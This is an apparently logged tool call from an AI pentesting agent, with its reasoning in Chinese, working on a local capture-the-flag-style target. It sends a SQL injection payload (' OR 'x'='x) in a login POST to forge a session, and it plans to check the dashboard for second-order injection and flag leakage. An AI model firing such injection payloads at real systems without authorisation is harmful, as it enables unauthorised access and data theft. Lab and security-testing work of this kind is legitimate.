# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用通配符payload生成session并访问dashboard，验证是否存在基于session内容的差异化渲染或二次注入

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应体是否包含非John Doe用户名或flag片段","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=test\u0026user_id=10032' OR 'x'='x\u0026password=test","redirect-times":0,"regexp-match":"(flag\\{|Welcome|admin|root|error|SQL)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"用通配符payload生成session并访问dashboard，验证是否存在基于session内容的差异化渲染或二次注入","identifier":"sqli_wildcard_session_check","next_movements":[{"id":"sqli_blind_boolean_extract","op":"done"},{"content":"验证session中存储的SQL payload是否在/dashboard触发二次注入或差异化渲染","id":"sqli_session_secondary_injection","op":"add"}]}
```

